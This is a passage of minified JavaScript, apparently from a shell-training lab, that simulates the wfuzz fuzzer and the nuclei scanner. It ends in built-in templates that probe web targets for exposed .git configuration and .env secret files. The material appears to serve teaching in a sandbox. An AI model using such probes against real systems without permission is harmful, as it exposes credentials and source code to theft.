`);let H=new Pt(e),F=0,V=0,ne=null,J=null,ce=[],Q=async $=>{let w={url:Y(o,$),method:Y(s.X??(s.d!==void 0?"POST":"GET"),$),body:s.d===void 0?"":Y(s.d,$),headers:q.map(([D,ue])=>{let re=Y(ue,$);return[Y(D,$),re.startsWith("BASIC")?"Basic "+it(ze(re.slice(6))):re]})},A=s.L||s.follow?await U.follow(w):await U.send(w);if(!A.ok)return{err:A,q:w};let j=A.text;return{x:A,q:w,code:A.status,l:j.split(`
`).length-1,w:(j.match(/\w+/g)??[]).length,h:A.body.length,t:j}},c=($,w,A)=>`${String($).padStart(9,"0")}:   ${w.err?"XXX":`${w.code<300?X.grn:w.code<400?X.cyn:w.code<500?X.red:X.mag}${w.code}${X.r}`}        ${String(w.err?0:w.l).padEnd(5)}  L ${`${w.err?0:w.w} W`.padStart(9)}  ${`${w.err?0:w.h} Ch`.padStart(11)}      "${A.join(" - ")}"${s.v&&!w.err?`  ${w.x.headers.get("server")??""} ${w.x.headers.get("location")??""}`:""}
`,v=($,w)=>$.map(A=>A==="BBB"?String(J?.[w]??""):A),E=($,w)=>N[$]&&v(N[$],{c:"code",l:"l",w:"w",h:"h"}[$[1]]).includes(String(w)),I=$=>{if($.err)return!0;let w=["sc","sl","sw","sh"].filter(A=>N[A]);if(w.length||_){let A={sc:$.code,sl:$.l,sw:$.w,sh:$.h};if(!w.every(j=>E(j,A[j]))||_&&!_.test($.t))return!1}return!(E("hc",$.code)||E("hl",$.l)||E("hw",$.w)||E("hh",$.h)||Z&&Z.test($.t))};try{if(S.length){let $=h.map((w,A)=>S[A]??"");J=await Q($),e.out(c(0,J,$).replace(/\n$/,` (baseline)
`))}for(let $ of y){F++;let w=await Q($);if(w.err&&["dns","refused"].includes(w.err.error.code)&&F===1)return H.clear(),e.err(`Unhandled exception: Pycurl error ${w.err.error.code==="dns"?`6: Could not resolve host: ${Oe(w.q.url)?.hostname}`:`7: Failed to connect to ${Oe(w.q.url)?.hostname} port ${Oe(w.q.url)?.port}: Connection refused`}
`),255;if(!I(w)){V++,H.show(c(F,w,$).trimEnd());continue}H.clear(),w.x?.keep(),e.out(c(F,w,$)),ce.push([F,w,$])}}catch($){if(!($ instanceof ht))throw $;ne=$,H.clear(),e.err(`
Finishing pending requests...
`)}H.clear();let b=Math.max(.001,U.elapsed/1e3);if(e.out(`
Total time: ${b.toFixed(6)}
Processed Requests: ${F}
Filtered Requests: ${V}
Requests/sec.: ${(F/b).toFixed(4)}

`),s.f){let[$,w="raw"]=s.f.split(","),A=w==="json"?JSON.stringify(ce.map(([,j,D])=>({chars:j.h,code:j.code,payload:D.join(" - "),lines:j.l,location:j.x?.headers.get("location")??"",method:j.q.method,post_data:[],server:j.x?.headers.get("server")??"",url:j.q.url,words:j.w})))+`
`:w==="csv"?`id,response,lines,word,chars,request,success
`+ce.map(([j,D,ue])=>`${j},${D.code},${D.l},${D.w},${D.h},${ue.join(" - ")},1
`).join(""):ce.map(([j,D,ue])=>c(j,D,ue)).join("");Ie(e,$,A.replace(/\x1b\[[\d;]*m/g,""))}if(e.sh.note("wfuzz",ce.length),ne)throw ne;return 0}var At=class extends Error{},Le=e=>e==null?"":Array.isArray(e)?e.map(Le).join(""):String(e),_s=ut("nuclei"+Math.random()),fs=e=>e.flat(),mo={len:e=>e.length,to_lower:e=>Le(e).toLowerCase(),tolower:e=>Le(e).toLowerCase(),to_upper:e=>Le(e).toUpperCase(),toupper:e=>Le(e).toUpperCase(),contains:(e,t)=>Le(e).includes(Le(t)),contains_any:(e,...t)=>fs(t).some(s=>Le(e).includes(Le(s))),contains_all:(e,...t)=>fs(t).every(s=>Le(e).includes(Le(s))),starts_with:(e,...t)=>fs(t).some(s=>Le(e).startsWith(Le(s))),ends_with:(e,...t)=>fs(t).some(s=>Le(e).endsWith(Le(s))),equals_any:(e,...t)=>fs(t).some(s=>Le(e)===Le(s)),regex:(e,t)=>{let s=at(Le(e));if(!s)throw new At(`invalid regex: ${e}`);return s.test(Le(t))},md5:e=>mt(Le(e)),sha1:e=>Bt(Ls($t(Le(e)))),sha256:e=>Bt(Ns($t(Le(e)))),base64:e=>it(ze(Le(e))),base64_decode:e=>Nt(pn(Le(e))??""),base64_py:e=>it(ze(Le(e)))+`
`,url_encode:e=>Dt(Le(e)),url_decode:e=>{try{return decodeURIComponent(Le(e).replace(/\+/g," "))}catch{return Le(e)}},hex_encode:e=>Bt($t(Le(e))),hex_decode:e=>(Le(e).match(/../g)??[]).map(t=>String.fromCharCode(parseInt(t,16))).join(""),html_escape:e=>Le(e).replace(/[&<>"']/g,t=>`&#${t.charCodeAt(0)};`),html_unescape:e=>Le(e).replace(/&#(\d+);/g,(t,s)=>String.fromCharCode(+s)).replace(/&lt;/g,"<").replace(/&gt;/g,">").replace(/&quot;/g,'"').replace(/&amp;/g,"&"),trim:(e,t)=>{let s=Le(e);for(;s&&t.includes(s[0]);)s=s.slice(1);for(;s&&t.includes(s.at(-1));)s=s.slice(0,-1);return s},trim_space:e=>Le(e).trim(),trim_prefix:(e,t)=>Le(e).startsWith(t)?Le(e).slice(t.length):Le(e),trim_suffix:(e,t)=>Le(e).endsWith(t)?Le(e).slice(0,-t.length):Le(e),replace:(e,t,s)=>Le(e).split(Le(t)).join(Le(s)),replace_regex:(e,t,s)=>Le(e).replace(at(Le(t),"g")??/(?!)/,Le(s)),reverse:e=>[...Le(e)].reverse().join(""),repeat:(e,t)=>Le(e).repeat(Math.min(1e4,+t)),concat:(...e)=>e.map(Le).join(""),join:(e,...t)=>fs(t).map(Le).join(Le(e)),split:(e,t,s)=>{let n=Le(e).split(Le(t));return s&&n.length>s?[...n.slice(0,s-1),n.slice(s-1).join(Le(t))]:n},to_number:e=>Number(e),to_string:Le,rand_int:(e=0,t=2147483647)=>_s.int(+e,+t),rand_base:(e,t)=>_s.str(+e,t||void 0),rand_text_alpha:e=>_s.str(+e,"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"),rand_text_numeric:e=>_s.str(+e,"0123456789"),rand_text_alphanumeric:e=>_s.str(+e),rand_char:e=>_s.str(1,e||void 0),unix_time:()=>Math.floor(Date.now()/1e3),compare_versions:(e,...t)=>t.every(s=>{let n=/^\s*(>=|<=|>|<|=|~)?\s*([\d.]+)/.exec(Le(s));if(!n)return!1;let o=Le(e).split(".").map(h=>parseInt(h)||0),u=n[2].split(".").map(Number),i=0;for(let h=0;h<Math.max(o.length,u.length)&&!i;h++)i=(o[h]??0)-(u[h]??0);return{">":i>0,"<":i<0,">=":i>=0,"<=":i<=0,"=":i===0,"~":i===0}[n[1]??"="]}),mmh3:null,line_starts_with:(e,...t)=>Le(e).split(`
`).some(s=>fs(t).some(n=>s.startsWith(n))),line_ends_with:(e,...t)=>Le(e).split(`
`).some(s=>fs(t).some(n=>s.endsWith(n)))};delete mo.mmh3;var Oa=e=>{let t=[],s=/\s*(?:(\d+(?:\.\d+)?)|("(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|`[^`]*`)|([A-Za-z_][\w-]*(?:\.[\w-]+)*)|(&&|\|\||==|!=|<=|>=|=~|!~|[-+*/%<>!(),[\]]))/y,n=0;for(;n<e.length&&!/^\s*$/.test(e.slice(n));){s.lastIndex=n;let o=s.exec(e);if(!o)throw new At(`Cannot transition token types in: ${e.slice(n,n+20)}`);n=s.lastIndex,o[1]!==void 0?t.push(["n",+o[1]]):o[2]!==void 0?t.push(["s",o[2][0]==="`"?o[2].slice(1,-1):o[2].slice(1,-1).replace(/\\(.)/g,(u,i)=>({n:`
`,r:"\r",t:"	"})[i]??(/["'\\]/.test(i)?i:"\\"+i))]):t.push(o[3]!==void 0?["i",o[3]]:["o",o[4]])}return t};function Nn(e,t){let s=Oa(e),n=0,o=y=>s[n]?.[0]==="o"&&s[n][1]===y,u=y=>{if(!o(y))throw new At(`Unexpected ${s[n]?`token '${s[n][1]}'`:"end of expression"}, expected '${y}' in: ${e}`);n++},i=()=>{let y=s[n];if(!y)throw new At(`Unexpected end of expression: ${e}`);if(o("!"))return n++,!S(i());if(o("-"))return n++,-i();if(o("(")){n++;let C=P();return u(")"),C}if(n++,y[0]==="n"||y[0]==="s")return y[1];if(y[0]!=="i")throw new At(`Unexpected token '${y[1]}' in: ${e}`);if(o("(")){n++;let C=[];if(!o(")"))for(;;){if(C.push(P()),o(",")){n++;continue}break}u(")");let N=mo[y[1]];if(!Object.hasOwn(mo,y[1]))throw new At(`Undefined function ${y[1]}`);return N(...C)}if(y[1]==="true"||y[1]==="false")return y[1]==="true";if(Object.hasOwn(t,y[1]))return t[y[1]];throw new At(`No parameter '${y[1]}' found.`)},h=()=>{let y=i();for(;o("*")||o("/")||o("%");){let C=s[n++][1],N=i();y=C==="*"?y*N:C==="/"?y/N:y%N}return y},q=()=>{let y=h();for(;o("+")||o("-");){let C=s[n++][1],N=h();y=C==="-"?y-N:typeof y=="number"&&typeof N=="number"?y+N:Le(y)+Le(N)}return y},p=()=>{let y=q();for(;;){let C=s[n]?.[0]==="o"?s[n][1]:"";if(!["==","!=","<",">","<=",">=","=~","!~"].includes(C))return y;n++;let N=q(),Z=typeof y=="number"||typeof N=="number"?Number(y)===Number(N):Le(y)===Le(N);y=C==="=="?Z:C==="!="?!Z:C==="<"?y<N:C===">"?y>N:C==="<="?y<=N:C===">="?y>=N:C==="=~"?!!at(Le(N))?.test(Le(y)):!at(Le(N))?.test(Le(y))}},S=y=>typeof y=="string"?y==="true":!!y,m=()=>{let y=p();for(;o("&&");){n++;let C=p();y=S(y)&&S(C)}return y},P=()=>{let y=m();for(;o("||");){n++;let C=m();y=S(y)||S(C)}return y},O=P();if(n<s.length)throw new At(`Unexpected token '${s[n][1]}' in: ${e}`);return O}var Yt=(e,t)=>String(e).replace(/\{\{([\s\S]*?)\}\}/g,(s,n)=>{try{return Le(Nn(n.trim(),t))}catch{return s}});var ii=["info","low","medium","high","critical","unknown"],dt=e=>e==null?[]:Array.isArray(e)?e:[e],go="v3.4.10",Ca=new Set(["word","regex","status","size","dsl","binary","xpath"]),ja=new Set(["regex","kval","json","dsl","xpath"]);function Ia(e){let t=[];if(!e||typeof e!="object"||Array.isArray(e))return["yaml: the file is not a template"];e.id?/^([a-zA-Z0-9]+[-_])*[a-zA-Z0-9]+$/.test(e.id)||t.push(`field 'id' has invalid format: ${e.id}`):t.push("field 'id' is missing"),e.info?.name||t.push("field 'info.name' is missing"),e.info?.author||t.push("field 'info.author' is missing"),e.info?.severity?ii.includes(String(e.info.severity).toLowerCase())||t.push(`Invalid severity: ${e.info.severity}`):t.push("field 'info.severity' is missing");let s=e.http??e.requests,n=["dns","tcp","network","headless","ssl","websocket","whois","code","javascript","file","workflows","flow"].find(o=>e[o]);return s?(n&&t.push(`'${n}' is not simulated here`),Array.isArray(s)?s.forEach((o,u)=>{let i=`http[${u}]`;if(!o||typeof o!="object"){t.push(`${i}: cannot unmarshal !!str \`${String(o).slice(0,7)}...\` into http.Request`);return}!o.path&&!o.raw&&t.push(`${i}: 'path' or 'raw' is missing`),o.path&&o.raw&&t.push(`${i}: 'path' and 'raw' exclude each other`),o.path&&!Array.isArray(o.path)&&t.push(`${i}: 'path' must be a list`);for(let h of dt(o.matchers))if(!Ca.has(h?.type))t.push(`${i}: unknown matcher type specified: ${h?.type}`);else if(h.type==="xpath"||h.type==="binary")t.push(`${i}: matcher ${h.type} is not simulated here`);else{let q={word:"words",regex:"regex",status:"status",size:"size",dsl:"dsl"}[h.type];if(dt(h[q]).length||t.push(`${i}: matcher ${h.type} needs the list '${q}'`),h.type==="regex")for(let p of dt(h.regex))at(String(p))||t.push(`${i}: could not compile regex: ${p}`);h.condition&&!["and","or"].includes(h.condition)&&t.push(`${i}: unknown condition specified: ${h.condition}`)}o["matchers-condition"]&&!["and","or"].includes(o["matchers-condition"])&&t.push(`${i}: unknown matchers-condition: ${o["matchers-condition"]}`);for(let h of dt(o.extractors))if(!ja.has(h?.type))t.push(`${i}: unknown extractor type specified: ${h?.type}`);else if(h.type==="xpath")t.push(`${i}: extractor xpath is not simulated here`);else if(h.type==="regex")for(let q of dt(h.regex))at(String(q))||t.push(`${i}: could not compile regex: ${q}`);o.attack&&!["batteringram","pitchfork","clusterbomb"].includes(o.attack)&&t.push(`${i}: unknown attack type: ${o.attack}`)}):t.push("'http' must be a list. Put a dash before the first key")):t.push(n?`the protocol '${n}' is not simulated here, only http`:"no requests defined"),t}var Pa=(e,t)=>{try{let s=[],n=new nr;for(let o of n.run?n.run(e,JSON.parse(t)):[])s.push(o);return s}catch{return null}},Ua=(e,t)=>{let s;try{s=[JSON.parse(t)]}catch{return[]}let n=Pa(e,t);if(n?.length)return n.map(o=>typeof o=="object"?JSON.stringify(o):String(o));for(let o of e.trim().matchAll(/\.([A-Za-z_][\w-]*)|\["([^"]+)"\]|\[(\d*)\]|\.\s*$|\|/g)){let u=o[1]??o[2];u!==void 0?s=s.map(i=>i?.[u]).filter(i=>i!==void 0):o[3]===""?s=s.flatMap(i=>Array.isArray(i)?i:Object.values(i??{})):o[3]!==void 0&&(s=s.map(i=>i?.[+o[3]]).filter(i=>i!==void 0))}return s.map(o=>typeof o=="object"?JSON.stringify(o):String(o))};async function qa(e,t,s,n,{c:o,dbg:u=()=>{},extra:i={}}={}){let h=Oe(s),q=s.replace(/\/$/,""),p=ut(t.id+s+Math.random()),S={BaseURL:q,RootURL:`${h.scheme}://${h.host}`,Hostname:h.host,Host:h.hostname,Port:h.port,Path:h.path,File:h.path.split("/").pop(),Scheme:h.scheme,FQDN:h.hostname,randstr:p.str(27),...i};for(let O=1;O<6;O++)S["randstr_"+O]=p.str(27);for(let[O,y]of Object.entries(t.variables??{}))S[O]=typeof y=="string"?Yt(y,S):y;let m=new Ht(e.c.sh.now),P=!1;for(let O of t.http??t.requests){let y={};for(let[U,X]of Object.entries(O.payloads??{}))if(typeof X=="string"){let Y=xe(o,X);if(Y===null)throw new At(`the file for payload '${U}' could not be read: ${X}`);y[U]=Pe(Y)}else y[U]=dt(X).map(String);let C=Object.keys(y),N=[{}];if(C.length){let U=O.attack??"batteringram";U==="pitchfork"?N=y[C[0]].slice(0,Math.min(...C.map(X=>y[X].length))).map((X,Y)=>Object.fromEntries(C.map(H=>[H,y[H][Y]]))):U==="clusterbomb"?N=C.reduce((X,Y)=>X.flatMap(H=>y[Y].map(F=>({...H,[Y]:F}))),[{}]):N=C.flatMap(X=>y[X].map(Y=>({[X]:Y})))}N=N.slice(0,2e4);let Z=O.raw?dt(O.raw).map(U=>({raw:String(U)})):dt(O.path).map(U=>({path:String(U)})),_=/_\d+\b/.test(JSON.stringify([O.matchers,O.extractors]))||O["req-condition"],x=!1;for(let U of N){if(x)break;let X={...S,...U},Y=0;for(let H of Z){Y++;let F;if(H.raw){let b=Yt(Yt(H.raw,X),X).replace(/\r?\n/g,`
`),$=ps(b);if(!$)throw new At("could not parse raw request");F={method:$.method,url:/^https?:/.test($.target)?$.target:`${h.scheme}://${h.host}${$.target}`,headers:$.headers,body:$.body,rawPath:!0}}else F={method:String(O.method??"GET").toUpperCase(),url:Yt(Yt(H.path,X),X),headers:Object.entries(O.headers??{}).map(([b,$])=>[b,Yt(String($),X)]),body:O.body?Yt(String(O.body),X):""};if(/^https?:\/\/[^/?]+$/.test(F.url)&&(F.url+="/"),/\{\{interactsh/.test(F.url+JSON.stringify(F.headers)+F.body))throw new At("interactsh is not simulated here");if(!O["disable-cookie"]){let b=m.header(F.url,{});b&&!F.headers.some(([$])=>/^cookie$/i.test($))&&F.headers.push(["Cookie",b])}let V=O.redirects||O["host-redirects"]?await e.follow(F,O["max-redirects"]??10):await e.send(F);if(u(F,V),!V.ok)continue;for(let b of V.headers.all("set-cookie"))m.set(b,V.finalURL??F.url);let ne=[...V.headers].map(([b,$])=>`${b}: ${$}`).join(`
`),J={status_code:V.status,content_length:V.body.length,body:V.text,header:`HTTP/1.1 ${V.status} ${V.reason}
${ne}`,all_headers:ne,duration:V.ms/1e3,response:`HTTP/1.1 ${V.status} ${V.reason}
${ne}

${V.text}`,raw:V.text,request:V.sent,host:s,matched:F.url,type:"http"};for(let[b,$]of V.headers){let w=b.toLowerCase().replace(/-/g,"_");J[w]=J[w]?`${J[w]}; ${$}`:$}for(let b of["set_cookie","location","content_type","server"])J[b]??="";Object.assign(X,J);for(let[b,$]of Object.entries(J))X[`${b}_${Y}`]=$;let ce=b=>{let $=(b??"body").replace(/-/g,"_").toLowerCase();return $==="all"?J.response:$==="header"||$==="headers"?J.header:$ in X?String(X[$]):""},Q=b=>{let $=b.condition==="and",w=(j,D)=>$?j.every(D):j.some(D),A;switch(b.type){case"status":A=dt(b.status).includes(V.status);break;case"size":A=dt(b.size).includes(ce(b.part).length);break;case"word":{let j=ce(b.part),D=b["case-insensitive"];D&&(j=j.toLowerCase()),A=w(dt(b.words),ue=>{let re=Yt(String(ue),X);return D&&(re=re.toLowerCase()),j.includes(re)});break}case"regex":{let j=ce(b.part);A=w(dt(b.regex),D=>!!at(Yt(String(D),X))?.test(j));break}case"dsl":A=w(dt(b.dsl),j=>{try{let D=Nn(String(j),X);return D===!0||D==="true"}catch(D){if(/No parameter/.test(D.message))return!1;throw D}});break;default:A=!1}return b.negative?!A:A},c=[],v=[];for(let b of dt(O.extractors)){let $=[];if(b.type==="regex"){let w=ce(b.part);for(let A of dt(b.regex))for(let j of w.matchAll(at(String(A),"g")??/(?!)/g))$.push(j[b.group??0]??"")}else if(b.type==="kval")for(let w of dt(b.kval)){let A=X[String(w).toLowerCase().replace(/-/g,"_")]??m.list.find(j=>j.name===w)?.value;A&&$.push(String(A))}else if(b.type==="json")for(let w of dt(b.json))$.push(...Ua(String(w),ce(b.part)));else if(b.type==="dsl")for(let w of dt(b.dsl))try{$.push(String(Nn(String(w),X)))}catch{}$=[...new Set($)].slice(0,50),b.name&&$.length&&(X[b.name]=$[0],S[b.name]=$[0]),b.internal||(c.push(...$),b.name&&$.length&&v.push([b.name,$]))}if(_&&Y<Z.length)continue;let E=dt(O.matchers).filter(b=>!b.internal||!0),I=b=>{P=!0,V.keep(),n({name:b,url:V.finalURL??F.url,extracted:c,meta:U,x:V,req:F}),O["stop-at-first-match"]&&(x=!0)};if(E.length)if(O["matchers-condition"]==="and")E.every(Q)&&I(E.find(b=>b.name)?.name??null);else{let b=E.filter(Q);if(b.some($=>$.name))for(let $ of b)I($.name??null);else b.length&&I(null)}else if(c.length){if(v.length)for(let[b,$]of v)P=!0,V.keep(),n({name:b,url:V.finalURL??F.url,extracted:$,meta:U,x:V,req:F});else I(null);O["stop-at-first-match"]&&(x=!0)}if(x)break}}}return P}async function ai(e){let t={u:"many",target:"many",l:"str",list:"str",t:"many",templates:"many",tags:"many",etags:"many",id:"many","template-id":"many",eid:"many",s:"many",severity:"many",es:"many","exclude-severity":"many",a:"many",tl:"bool",validate:"bool",td:"bool",o:"str",output:"str",silent:"bool",nc:"bool","no-color":"bool",j:"bool",jsonl:"bool",json:"bool",H:"many",header:"many",V:"many",var:"many",proxy:"str",p:"str",rl:"int","rate-limit":"int",c:"int",concurrency:"int",bs:"int",timeout:"int",retries:"int",v:"bool",verbose:"bool",debug:"bool",dreq:"bool","debug-req":"bool",dresp:"bool","debug-resp":"bool",stats:"bool",version:"bool",duc:"bool","disable-update-check":"bool",ni:"bool","no-interactsh":"bool",ut:"bool","update-templates":"bool",up:"bool",fr:"bool","follow-redirects":"bool",me:"str","markdown-export":"str",h:"bool",help:"bool",nh:"bool","no-httpx":"bool",dast:"bool",as:"bool","automatic-scan":"bool",w:"str",iserver:"str",headless:"bool",nmhe:"bool"},{o:s}=Ct(e.args,t,{code:1}),n=e.tty&&!(s.nc||s["no-color"])?He:Object.fromEntries(Object.keys(He).map(A=>[A,""])),o=s.silent,u=(A,j)=>{o&&A!=="FTL"||e.err(`[${n[{INF:"blu",WRN:"yel",FTL:"bred",ERR:"red",VER:"cyn"}[A]]}${A}${n.r}] ${j}
`)},i=(...A)=>A.flatMap(j=>dt(s[j])).flatMap(j=>j.split(",")).map(j=>j.trim()).filter(Boolean);if(s.version)return u("INF",`Nuclei Engine Version: ${go}`),0;if(s.h||s.help)return e.out(`Nuclei is a fast, template based vulnerability scanner focusing
on extensive configurability, massive extensibility and ease of use.

Usage:
  nuclei [flags]

Flags:
TARGET:
   -u, -target string[]  target URLs/hosts to scan
   -l, -list string      path to file containing a list of target URLs/hosts to scan (one per line)

TEMPLATES:
   -t, -templates string[]  list of template or template directory to run (comma-separated, file)
   -tl                      list all available templates
   -validate                validate the passed templates to nuclei

FILTERING:
   -tags string[]             templates to run based on tags
   -etags string[]            templates to exclude based on tags
   -id, -template-id string[]  templates to run based on template ids
   -s, -severity value[]      templates to run based on severity. Possible values: info, low, medium, high, critical, unknown
   -es value[]                templates to exclude based on severity

OUTPUT:
   -o, -output string  output file to write found issues/vulnerabilities
   -silent             display findings only
   -nc, -no-color      disable output content coloring (ANSI escape codes)
   -j, -jsonl          write output in JSONL(ines) format

CONFIGURATIONS:
   -H, -header string[]  custom header/cookie to include in all http request in header:value format
   -V, -var value        custom vars in key=value format
   -p, -proxy string     http proxy to use (http://127.0.0.1:8118)
   -timeout int          time to wait in seconds before timeout (default 10)

RATE-LIMIT:
   -rl, -rate-limit int   maximum number of requests to send per second (default 150)
   -c, -concurrency int  maximum number of templates to be executed in parallel (default 25)

DEBUG:
   -debug     show all requests and responses
   -dreq      show all sent requests
   -dresp     show all received responses
   -v         show verbose output
   -version   show nuclei version

The templates of this lab are in ~/nuclei-templates. Look into one, then write your own.
Not simulated: dns, tcp, headless, javascript, code, workflows, flow, interactsh
`),0;for(let A of["headless","as","automatic-scan","dast","w","iserver","me","markdown-export"])if(s[A])return e.err(`[FTL] Could not run nuclei: -${A} is not simulated here
`),1;let h=`${e.who.home}/nuclei-templates`,q=i("t","templates");if(s.ut||s["update-templates"])return u("INF","No new updates found for nuclei templates"),0;let p=[],S=A=>{let j=e.vfs.tryGet(A);if(!j)return!1;if(j.t==="d"){for(let D of[...j.c.keys()].sort())S(`${A}/${D}`);return!0}return/\.ya?ml$/.test(A)&&p.push(A),!0},m=0;for(let A of q.length?q:[h]){let j=[e.abs(A),`${h}/${A}`].find(D=>e.vfs.exists(D));!j||!S(j)?(m++,u("ERR",`Could not find template '${A}': could not find file: ${e.abs(A)}`)):e.vfs.tryGet(j).t==="f"&&!p.includes(j)&&p.push(j)}let P=[],O=0;for(let A of[...new Set(p)]){let j=null,D;try{j=Cs(xe(e,A)??""),D=Ia(j)}catch(ue){D=[`yaml: ${ue.line?`line ${ue.line}: `:""}${ue.message}`]}if(D.length){O++,(s.validate||q.length)&&u(s.validate?"ERR":"WRN",`Could not ${s.validate?"validate":"load"} template ${A}: ${D.join("; ")}`);continue}P.push({f:A,t:j,sev:String(j.info.severity).toLowerCase(),tags:dt(j.info.tags).flatMap(ue=>String(ue).split(",")).map(ue=>ue.trim().toLowerCase())})}if(s.validate)return!O&&!m?(u("INF","All templates validated successfully"),0):(u("FTL","Could not validate templates: errors occurred during template validation"),1);let y=i("tags").map(A=>A.toLowerCase()),C=i("etags").map(A=>A.toLowerCase()),N=i("id","template-id"),Z=i("eid"),_=i("s","severity").map(A=>A.toLowerCase()),x=i("es","exclude-severity").map(A=>A.toLowerCase());for(let A of[..._,...x])if(!ii.includes(A))return e.err(`[FTL] Could not run nuclei: invalid value "${A}" for flag -severity: Invalid severity: ${A}
`),1;let U=(A,j)=>new RegExp("^"+A.replace(/[.+^${}()|[\]\\]/g,"\\$&").replace(/\*/g,".*")+"$").test(j),X=P.filter(A=>(!y.length||y.some(j=>A.tags.includes(j)))&&!C.some(j=>A.tags.includes(j))&&(!N.length||N.some(j=>U(j,A.t.id)))&&!Z.some(j=>U(j,A.t.id))&&(!_.length||_.includes(A.sev))&&!x.includes(A.sev));if(s.tl)return e.out(X.map(A=>A.f.replace(h+"/","")+`
`).join("")),0;let Y=i("u","target"),H=s.l??s.list;if(H){let A=xe(e,H);if(A===null)return u("FTL",`Could not create runner: could not open targets file: open ${H}: ${tt(e,H)}`),1;Y.push(...Pe(A))}!Y.length&&e.stdin&&Y.push(...Pe(e.stdin));let F=[...new Set(Y.map(A=>A.trim()).filter(Boolean))];if(o||e.err(`
                nuclei  ${go}

`),!X.length)return u("FTL","Could not run nuclei: no templates provided for scan"),1;if(!F.length)return u("FTL","Could not run nuclei: no targets provided. Use -u or -l"),1;let V=i("H","header").map(A=>{let j=A.indexOf(":");return[A.slice(0,j<0?void 0:j).trim(),j<0?"":A.slice(j+1).trim()]}),ne={};for(let A of[...dt(s.V),...dt(s.var)]){let j=A.indexOf("=");j>0&&(ne[A.slice(0,j)]=A.slice(j+1))}u("INF",`Current nuclei version: ${go} (latest)`),u("INF",`Templates loaded for current scan: ${X.length}`),u("INF",`Targets loaded for current scan: ${F.length}`);let J=X.filter(A=>!A.f.startsWith(h));J.length&&u("WRN",`Loading ${J.length} unsigned templates for scan. Use with caution.`);let ce=new Ye(e,{via:"nuclei",ua:"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",proxy:s.p??s.proxy,insecure:!0,timeout:s.timeout??10,threads:Math.min(50,s.c??s.concurrency??25),rate:s.rl??s["rate-limit"]??150,extra:V}),Q=[],c=s.j||s.jsonl||s.json,v=0,E=null,I={info:"blu",low:"grn",medium:"yel",high:"red",critical:"bmag",unknown:"dim"},b=[];try{for(let A of F){if(/^https?:\/\//.test(A)||(A=`${(await ce.send({url:`https://${A}/`})).ok?"https":"http"}://${A}`),!Oe(A)){u("WRN",`Skipped ${A}: invalid URL`);continue}let j=await ce.send({url:A});if(!j.ok){u("INF",`Skipped ${Oe(A).host} from target list as found unresponsive permanently: ${j.error.code==="dns"?"no address found for host":j.error.code==="refused"?"port closed or filtered":j.error.text}`);continue}b.push(A);for(let D of X){let ue=(re,G)=>{(s.debug||s.dreq||s["debug-req"])&&u("INF",`[${D.t.id}] Dumped HTTP request for ${re.url}

${G.sent??""}`),(s.debug||s.dresp||s["debug-resp"])&&G.ok&&u("INF",`[${D.t.id}] Dumped HTTP response ${re.url}

${G.raw.slice(0,3e3)}`),(s.v||s.verbose)&&u("VER",`[${D.t.id}] Sent HTTP request to ${re.url}`)};try{await qa(ce,D.t,A,re=>{v++;let G=D.t.id+(re.name?":"+re.name:""),te=Object.entries(re.meta??{}),L=`[${G}] [http] [${D.sev}] ${re.url}${re.extracted.length?` [${re.extracted.map(K=>JSON.stringify(K)).join(",")}]`:""}${te.length?` [${te.map(([K,d])=>`${K}=${JSON.stringify(d)}`).join(",")}]`:""}`;if(c){let K=Oe(re.url),d=JSON.stringify({template:D.f.replace(h+"/",""),"template-id":D.t.id,"template-path":D.f,info:{name:D.t.info.name,author:dt(D.t.info.author).flatMap(T=>String(T).split(",")),tags:D.tags,description:D.t.info.description,severity:D.sev},...re.name?{"matcher-name":re.name}:{},type:"http",host:K.hostname,port:String(K.port),scheme:K.scheme,url:A,path:K.path,"matched-at":re.url,...re.extracted.length?{"extracted-results":re.extracted}:{},request:re.x.sent,response:re.x.raw.slice(0,4e3),ip:re.x.ip,timestamp:Ze("%Y-%m-%dT%H:%M:%S%:z",e.sh.now()),"curl-command":`curl -X '${re.req.method}' ${re.req.headers.map(([T,a])=>`-H '${T}: ${a}' `).join("")}'${re.req.url}'`,"matcher-status":!0});e.out(d+`
`),Q.push(d)}else e.out(`[${n.bgrn}${D.t.id}${n.r}${re.name?`:${n.bgrn}${re.name}${n.r}`:""}] [${n.bblu}http${n.r}] [${n[I[D.sev]]}${D.sev}${n.r}] ${re.url}${L.slice(`[${G}] [http] [${D.sev}] ${re.url}`.length)}
`),Q.push(L)},{c:e,dbg:ue,extra:ne})}catch(re){if(!(re instanceof At))throw re;u("WRN",`[${D.t.id}] Could not execute request for ${A}: ${re.message}`)}}}}catch(A){if(!(A instanceof ht))throw A;E=A,u("INF","CTRL+C pressed: Exiting")}let $=ce.elapsed;u("INF",`Scan completed in ${$<1e3?`${$.toFixed(3)}ms`:`${($/1e3).toFixed(3)}s`}. ${v?`${v} match${v>1?"es":""} found.`:"No results found."}`);let w=s.o??s.output;if(w&&Ie(e,w,Q.map(A=>A+`
`).join("")),e.sh.note("nuclei",v),e.sh.note("nuclei.templates",J.map(A=>A.t.id).join()),E)throw E;return 0}var gt=(e,t,s,n,o,u)=>[e,`id: ${e}

info:
  name: ${t}
  author: shellschool
  severity: ${s}
  description: ${o}
  tags: ${n}

${u.trim()}
`],Ut=(e,t)=>`http:
  - method: GET
    path:
${[e].flat().map(s=>`      - "{{BaseURL}}${s}"`).join(`
`)}
${t}`,on=(e,t=200,s="")=>`
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
${[e].flat().map(n=>`          - '${n}'`).join(`
`)}
${s}
      - type: status
        status:
          - ${t}
`,li=Object.fromEntries([["http/exposures/configs",gt("git-config","Git Configuration - Detect","medium","config,git,exposure","The folder .git can be read. The whole source code may be downloaded.",Ut("/.git/config",on("[core]")))],["http/exposures/configs",gt("git-head","Git HEAD File - Detect","medium","config,git,exposure","The file .git/HEAD can be read.",Ut("/.git/HEAD",`
    matchers:
      - type: regex
        part: body
        regex:
          - '^ref: refs/heads/'
`))],["http/exposures/configs",gt("dotenv-file","Environment File - Detect","high","config,exposure,env","A file .env with settings, often also with passwords, can be read.",Ut(["/.env","/.env.bak","/.env.local","/.env.old"],`
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '(?m)^[A-Z][A-Z0-9_]+='
      - type: word
        part: body
        negative: true
        words:
          - '<html'
      - type: status
        status:
          - 200
